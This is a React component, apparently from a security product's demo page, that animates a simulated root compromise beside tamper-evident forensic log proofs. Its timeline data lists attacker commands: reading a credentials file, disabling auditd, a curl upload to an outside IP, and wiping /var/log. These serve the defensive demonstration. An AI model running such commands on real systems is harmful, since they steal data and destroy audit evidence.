import React, { useEffect, useState } from 'react'
import { motion } from 'motion/react'
import { Check, CheckCircle2, Copy, Eye, KeyRound, Play, RotateCcw, ShieldCheck, XCircle } from 'lucide-react'
import { SpotlightCard } from './ui/SpotlightCard'

const TIMELINE_ROWS = [
  {
    ts: '14:01:12Z',
    stage: 'Canary Credential Touch',
    hostCmd: 'cat /opt/hsp-decoy/.aws_prod_credentials',
    hostState: 'Erased locally when attacker wipes /var/log',
    vaultTech: 'T1552.001 · Canary Tripwire',
    vaultProof: 'Merkle leaf #04 (0x00 || sha256) sealed off-host at receipt 14:01:12.041Z'
  },
  {
    ts: '14:01:18Z',
    stage: 'Kernel Audit Lock Test',
    hostCmd: 'auditctl -D && auditctl -e 0',
    hostState: 'Blocked by kernel (-EPERM: auditd -e 2 immutable lock)',
    vaultTech: 'T1562.001 · Impair Defenses',
    vaultProof: 'EXECVE argv=["auditctl","-D"] signed by TPM2 ECDSA P-256 chain'
  },
  {
    ts: '14:01:22Z',
    stage: 'Exfiltration & DB Negative Proof',
    hostCmd: 'curl -k -T stage.tar https://198.51.100.77/drop',
    hostState: 'Shell history suppressed (HISTFILE=/dev/null)',
    vaultTech: 'T1041 · Zeek Out-of-Band Tap',
    vaultProof: '1,048,576 B egress from hsp-gw · 0 B & 0 sessions to hsp-db:5432'
  },
  {
    ts: '14:01:26Z',
    stage: 'Root Log Wipe vs. Silence Pinpoint',
    hostCmd: 'systemctl kill -s SIGKILL rsyslogd && rm -rf /var/log/*',
    hostState: '/var/log completely empty on compromised host',
    vaultTech: 'T1070.002 · Silence Is Evidence',
    vaultProof: 'Hex PROCTITLE decoded + signed 30s heartbeat silence pinpointed at 14:01:27Z'
  }
] as const

const DRILL_CMD = `# Run ZeroBlind Purple-Team Breach Drill & Verify RFC 6962 Merkle Proofs
python3 scripts/hsp-breach-drill.py --output-dir /tmp/zeroblind-drill --incident-id DRILL-2026-001

# Export Live ZeroBlind Vault Evidence Pack (2-of-N Hardware-Key Quorum via ssh-keygen -Y)
sudo hsp-incident freeze --incident-id INC-2026-001 \\
  --custodian-a alice --custodian-b bob --sig-a alice.sig --sig-b bob.sig`

export function FlightRecorderPanel(): React.JSX.Element {
  const [activeStep, setActiveStep] = useState<number>(3)
  const [playing, setPlaying] = useState<boolean>(false)
  const [copied, setCopied] = useState<boolean>(false)

  useEffect(() => {
    if (!playing) return
    const timer = setInterval(() => {
      setActiveStep((prev) => {
        if (prev >= TIMELINE_ROWS.length - 1) {
          setPlaying(false)
          return prev
        }
        return prev + 1
      })
    }, 1350)
    return () => clearInterval(timer)
  }, [playing])

  const startReplay = () => {
    setActiveStep(0)
    setPlaying(true)
  }

  const copyCmd = () => {
    navigator.clipboard?.writeText(DRILL_CMD)
    setCopied(true)
    setTimeout(() => setCopied(false), 1800)
  }

  return (
    <div>
      <motion.div
        initial={{ opacity: 0, y: 18 }}
        whileInView={{ opacity: 1, y: 0 }}
        viewport={{ once: true }}
        transition={{ duration: 0.5 }}
        className="flex flex-col gap-4 md:flex-row md:items-end md:justify-between"
      >
        <div>
          <div className="inline-flex items-center gap-2 rounded-full border border-[#30D158]/30 bg-[#30D158]/10 px-3 py-1 text-xs font-medium text-[#30D158]">
            <Eye className="h-3.5 w-3.5" />
            <span>ZeroBlind Flight Recorder &middot; 10.20.0.18:6514</span>
          </div>
          <h2 className="font-display mt-3 text-balance text-2xl font-bold tracking-tight text-white sm:text-4xl">
            Root compromise wipes the host.{' '}
            <span className="text-white/55">ZeroBlind keeps the forensic truth intact.</span>
          </h2>
        </div>

        <motion.button
          type="button"
          whileHover={{ scale: 1.03 }}
          whileTap={{ scale: 0.96 }}
          onClick={playing ? () => setPlaying(false) : startReplay}
          className="inline-flex items-center gap-2 self-start rounded-xl bg-gradient-to-r from-[#30D158] to-[#10B981] px-4 py-2.5 text-xs font-bold text-[#04130B] shadow-[0_0_26px_rgba(48,209,88,0.35)]"
        >
          {playing ? <RotateCcw className="h-3.5 w-3.5 animate-spin" /> : <Play className="h-3.5 w-3.5 fill-current" />}
          <span>{playing ? 'Simulating Live Attack...' : 'Replay Live Breach vs. Vault'}</span>
        </motion.button>
      </motion.div>

      {/* Three Cryptographic Guarantee Cards */}
      <div className="mt-6 grid grid-cols-1 gap-4 md:grid-cols-3">
        <SpotlightCard className="p-5" delay={0.05} spotlightColor="rgba(48, 209, 88, 0.18)">
          <div className="flex items-center gap-2 text-xs font-semibold text-[#30D158]">
            <ShieldCheck className="h-4 w-4" />
            <span>RFC 6962 Merkle Transparency</span>
          </div>
          <p className="mt-2 text-xs leading-relaxed text-white/65">
            60-second log batches are hash-chained, signed by OpenSSL&nbsp;3 <code className="font-mono-tech text-white">tpm2</code>{' '}
            ECDSA P-256 keys, and anchored with inclusion &amp; consistency proofs.
          </p>
        </SpotlightCard>

        <SpotlightCard className="p-5" delay={0.12} spotlightColor="rgba(10, 132, 255, 0.18)">
          <div className="flex items-center gap-2 text-xs font-semibold text-[#64D2FF]">
            <Eye className="h-4 w-4" />
            <span>Prove What Was NOT Stolen</span>
          </div>
          <p className="mt-2 text-xs leading-relaxed text-white/65">
            Passive out-of-band Zeek flow accounting (<code className="font-mono-tech text-white">hsp-tap</code>) proves
            exact egress byte counts and verifies zero sessions reached <code className="font-mono-tech text-white">hsp-db:5432</code>.
          </p>
        </SpotlightCard>

        <SpotlightCard className="p-5" delay={0.19} spotlightColor="rgba(167, 139, 250, 0.2)">
          <div className="flex items-center gap-2 text-xs font-semibold text-[#C4B5FD]">
            <KeyRound className="h-4 w-4" />
            <span>Two-Person Hardware Quorum</span>
          </div>
          <p className="mt-2 text-xs leading-relaxed text-white/65">
            Exporting an underwriter Incident Evidence Pack requires two distinct{' '}
            <code className="font-mono-tech text-white">ssh-keygen -Y verify</code> hardware-key signatures.
          </p>
        </SpotlightCard>
      </div>

      {/* Interactive Side-by-Side Attack Reconstruction */}
      <SpotlightCard className="mt-6 overflow-hidden p-0" hoverLift={false}>
        <div className="grid grid-cols-1 border-b border-white/10 bg-white/[0.03] text-xs font-semibold lg:grid-cols-12">
          <div className="border-b border-white/10 px-5 py-3.5 text-[#FF453A] lg:col-span-5 lg:border-r lg:border-b-0">
            Compromised Host View (<span className="font-mono-tech">hsp-gw /var/log</span> after root wipe)
          </div>
          <div className="flex items-center justify-between px-5 py-3.5 text-[#30D158] lg:col-span-7">
            <span>ZeroBlind Sealed Vault Proof (<span className="font-mono-tech">hsp-vault</span>)</span>
            <span className="font-mono-tech text-[11px] text-white/55">
              Step {activeStep + 1} / {TIMELINE_ROWS.length}
            </span>
          </div>
        </div>

        <div className="divide-y divide-white/8">
          {TIMELINE_ROWS.map((row, idx) => {
            const visible = idx <= activeStep
            const isCurrent = idx === activeStep
            return (
              <motion.div
                key={row.ts}
                onClick={() => {
                  setPlaying(false)
                  setActiveStep(idx)
                }}
                animate={{
                  opacity: visible ? 1 : 0.28,
                  backgroundColor: isCurrent ? 'rgba(10, 132, 255, 0.07)' : 'rgba(0, 0, 0, 0)'
                }}
                transition={{ duration: 0.3 }}
                className="grid cursor-pointer grid-cols-1 text-xs transition-colors hover:bg-white/[0.03] lg:grid-cols-12"
              >
                <div className="flex flex-col justify-between gap-2 border-b border-white/5 px-5 py-4 lg:col-span-5 lg:border-r lg:border-b-0">
                  <div className="flex items-center gap-2.5">
                    <span className="rounded-md bg-white/8 px-2 py-0.5 font-mono-tech text-[11px] text-white/65 tabular-nums">
                      {row.ts}
                    </span>
                    <code className="font-mono-tech truncate font-semibold text-white" translate="no">
                      {row.hostCmd}
                    </code>
                  </div>
                  <div className="flex items-center gap-2 text-white/60">
                    <XCircle className="h-3.5 w-3.5 shrink-0 text-[#FF453A]" />
                    <span>{row.hostState}</span>
                  </div>
                </div>

                <div className="flex flex-col justify-between gap-2 px-5 py-4 lg:col-span-7">
                  <div className="flex flex-wrap items-center justify-between gap-2">
                    <span className="rounded-full border border-[#30D158]/35 bg-[#30D158]/15 px-2.5 py-0.5 font-mono-tech text-[11px] font-semibold text-[#30D158]">
                      {row.vaultTech}
                    </span>
                    <span className="font-mono-tech text-[11px] text-white/50 tabular-nums">
                      Vault Receipt {row.ts}
                    </span>
                  </div>
                  <motion.div
                    initial={false}
                    animate={{ x: isCurrent ? [4, 0] : 0 }}
                    className="flex items-center gap-2 text-white/90"
                  >
                    <CheckCircle2 className="h-3.5 w-3.5 shrink-0 text-[#30D158]" />
                    <span>{row.vaultProof}</span>
                  </motion.div>
                </div>
              </motion.div>
            )
          })}
        </div>
      </SpotlightCard>

      {/* Breach Drill CLI Block */}
      <div className="zb-terminal mt-5 overflow-hidden">
        <div className="flex items-center justify-between border-b border-white/10 bg-white/[0.03] px-4 py-2.5">
          <span className="font-mono-tech text-xs text-white/60">ZeroBlind Purple-Team Breach Drill &amp; Quorum Freeze</span>
          <motion.button
            type="button"
            whileTap={{ scale: 0.95 }}
            onClick={copyCmd}
            className="inline-flex items-center gap-1.5 rounded-lg border border-white/12 bg-white/5 px-3 py-1 font-sans text-xs font-medium text-white hover:bg-white/10"
          >
            {copied ? <Check className="h-3.5 w-3.5 text-[#30D158]" /> : <Copy className="h-3.5 w-3.5" />}
            <span>{copied ? 'Copied' : 'Copy CLI'}</span>
          </motion.button>
        </div>
        <pre className="overflow-x-auto p-4 text-xs leading-relaxed text-[#64D2FF]" translate="no">
          {DRILL_CMD}
        </pre>
      </div>
    </div>
  )
}
